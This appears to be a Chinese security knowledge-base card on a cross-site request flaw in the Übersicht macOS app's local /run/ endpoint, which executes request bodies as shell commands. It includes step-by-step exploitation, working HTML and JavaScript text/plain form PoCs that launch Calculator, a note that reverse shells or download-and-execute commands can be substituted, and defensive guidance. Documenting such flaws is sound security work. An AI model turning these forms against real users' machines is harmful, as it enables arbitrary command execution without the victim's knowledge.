---
id: web-generic-csrf-uebersicht-localhost-run-shell-command-text-plain-form
title: 'Übersicht 本地 web 服务 /run/ 把 POST 请求体当 shell 命令：任意网页用 enctype=text/plain 表单跨域 POST 即可 RCE（命令写进 input 的 name 属性、末尾加 # 注释掉浏览器追加的 =nope）'
type: scenario
domain: web
path: web/generic/csrf
technique: uebersicht-localhost-run-csrf-text-plain-form-command
tags:
- web
- csrf
- localhost
- rce
- command-injection
- text-plain
- form-enctype
- macos
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T21:42:19+08:00'
  notes: '已对照原文及图11/13/15/16/17核对：127.0.0.1:41416 /run/、runShellCommand→post(''/run/'').send(command)、urlencoded 请求体 run=open+%2FApplications%2FCalculator.app 无效、enctype=text/plain 把命令写进 name 属性并以 # 注释掉浏览器追加的 =nope、修复为校验 Origin 均与原文一致；原文未给受影响版本。'
url: /docs/web/generic/csrf/web-generic-csrf-uebersicht-localhost-run-shell-command-text-plain-form/
draft: false
kb_aliases:
- Übersicht RCE
- Übersicht 远程命令执行
- text/plain 表单 构造请求体
- enctype text/plain 命令注入
- localhost CSRF RCE
- 127.0.0.1:41416 /run/
- 本地 web 服务 跨域 命令执行
- 本地服务 CSRF
---

## 一句话结论

Übersicht（macOS 桌面小部件应用）在 `127.0.0.1:41416` 起了一个本地 HTTP 服务，`POST /run/` 的请求体会被原样当 shell 命令执行，且不校验来源、没有 token：任意网页只要自动提交一个 `enctype="text/plain"` 的跨域表单，把命令写进 input 的 `name` 属性并在末尾加 ` #`，浏览器就会发出 `open /Applications/Calculator.app #=nope` 这样的原始请求体（`#` 之后的 `=nope` 被 shell 当注释忽略）——受害者打开页面即在本机执行任意命令。

## 原理

- **本地服务的暴露面**：Übersicht 的小部件运行在一个本地 web 页面里，服务绑定在 `127.0.0.1:41416`（本地回环，仅本机可访问，但这挡不住受害者自己的浏览器去访问）。`lsof -nP +c 15 | grep LISTEN` 能看到 `localnode` 监听 `127.0.0.1:41416`/`127.0.0.1:41417`；浏览器打开 `http://127.0.0.1:41416` 会看到 Übersicht 的服务页面。
- **sink 是“请求体即命令”**：小部件里可用 `runShellCommand`（前端 `import run from './runShellCommand'`），它实际是 `post('/run/').send(command)`——superagent 把字符串直接当请求体发出；服务端把 body 当命令交给 shell 执行。`/` 也会重定向到 `/run`。
- **为什么任意网页能打**：跨站 HTML 表单提交是“简单请求”，不需要 CORS 预检，响应读不到但请求已经发出并被本机服务执行；本地服务未校验 `Origin`/无 CSRF token，无法区分请求来自 Übersicht 自身页面还是第三方页面。
- **请求体构造难点与 `text/plain` 技巧**：默认表单 `application/x-www-form-urlencoded` 会把命令 URL 编码成 `run=open+%2FApplications%2FCalculator.app`（多出 `run=`、空格变 `+`、斜杠变 `%2F`），服务端拿到后不是合法命令、无反应。改用 `enctype="text/plain"`：浏览器按 `name=value` 原样拼接、不做 URL 编码，且会自动在 name 后补 `=`；把命令放进 `name` 属性并在末尾留一个空格加 `#`，value 写任意值（如 `nope`），最终 body 就是 `open /Applications/Calculator.app #=nope`——shell 里 `#` 开始注释，后面被忽略，命令正常执行。
- **修复**：Übersicht 后来校验请求的 `Origin` 头（文章认为这种修法值得商榷，但确实堵住了浏览器跨站发起的请求）。
- 边界：需要受害者本机正在运行 Übersicht；若服务绑定 `0.0.0.0` 则同网段可直接访问（文中顺带解释 127.0.0.1 vs 0.0.0.0 的区别）。

## 触发条件

- 受害者本机运行 Übersicht（或任意在 localhost 上暴露“请求体→shell”接口且不校验 Origin 的本地服务）。
- 攻击者知道或探测到本地端口/路径（Übersicht 为 `127.0.0.1:41416`，路径 `/run/`）。
- 受害者用浏览器访问攻击者页面并触发一次表单提交（可自动提交，无需交互）。
- 服务端未校验 Origin、无 token/认证。

## 利用步骤

1. 本机确认：`lsof -nP +c 15 | grep LISTEN` 看到 `localnode`/Übersicht 监听 `127.0.0.1:41416`，访问 `http://127.0.0.1:41416` 看服务页面。
2. 读前端代码确认 `runShellCommand` → `post('/run/').send(command)`，即 POST body 就是命令。
3. 先在本地用普通表单试：`<form method="POST" action="http://127.0.0.1:41416" ...><input name="run" value="open /Applications/Calculator.app"></form>` → 请求体变成 `run=open+%2FApplications%2FCalculator.app`，服务端无反应。
4. 改成 `<form method="POST" action="http://127.0.0.1:41416/run/" enctype="text/plain"><input name="open /Applications/Calculator.app #" value="nope"></form>` 并自动提交。
5. 观察请求体为 `open /Applications/Calculator.app #=nope`，`#` 后视为注释 → 计算器弹出（原文截图：Calculator 打开）。
6. 换成任意命令（反弹 shell、下载执行等）即可在受害者机器上以 Übersicht 进程权限执行。

## PoC

原文的 HTML 表单版：

```html
<form method="POST" action="http://127.0.0.1:41416/run/" enctype="text/plain">
  <input name="open /Applications/Calculator.app #" value="nope">
</form>
```

原文的 JS 动态构造版：

```javascript
const [form, input] = ["form", "input"].map(document.createElement.bind(document));
Object.entries({
  method: "POST",
  action: "http://127.0.0.1:41416/run/",
  enctype: "text/plain"
}).forEach(([key, value]) => form.setAttribute(key, value));
Object.entries({
  value: "nope",
  name: "open /Applications/Calculator.app #"
}).forEach(([key, value]) => input.setAttribute(key, value));
document.body.appendChild(form).appendChild(input);
form.submit();
```

实际请求体（原文截图 Request Payload）：

```text
open /Applications/Calculator.app #=nope
```

对照：默认 urlencoded 表单得到 `run=open+%2FApplications%2FCalculator.app`，不是合法命令。

## 变体与关联

- 同一思路的“CSRF 打本机 localhost 服务 → 命令执行”：[[web-generic-csrf-rclone-rc-config-create-command-exec]]（rclone RC API）、[[ai-security-agent-security-opencode-web-unauth-shell-cors-rce-cve-2026-22812]]（OpenCode web）、[[ai-security-mcp-security-inspector-cors-stdio-rce]]（MCP Inspector）、[[ai-security-mcp-security-browser-use-webui-gradio-origin-bypass-csrf-stdio-rce]]。
- `enctype="text/plain"` 表单构造任意原始请求体的另一用法（直发 JSON）：[[web-generic-csrf-json-text-plain-form-enctype]]（用 `value=` 吸收多余的 `=`）；本卡是用 `#` 注释吸收 `=`，并把整条命令放在 `name` 里。
- 若接口只收 JSON 或需要自定义头，则要换 `fetch`/DNS rebinding 等手段；见 [[web-generic-dns-rebinding-sop-bypass-interactive-cache-flood-websocket]]。
- 变体：其它“本地 HTTP 接口收请求体→交给 shell/eval”的桌面应用（本地代理、编辑器插件、AI CLI 的本地端口）同样可用该表单技巧。

## 检测与防御

- 服务端：校验 `Origin`/`Host` 头（缺失或非自身 origin 拒绝）；所有能触发本地动作的接口加随机 token（如每次启动生成、前端注入）；不要把“请求体”直接当 shell 命令。
- 绑定/网络：本地服务不要绑定 `0.0.0.0`；只监听 127.0.0.1 仍会被浏览器访问，必须做来源校验。
- 浏览器侧：升级到修复版本（校验 Origin）；限制在无敏感权限的浏览器里访问不可信页面。
- 检测：本地日志里出现来自非自身页面的 `/run/` 请求、请求体含 `#`/换行/重定向符；`Origin: null` 或外部站点。
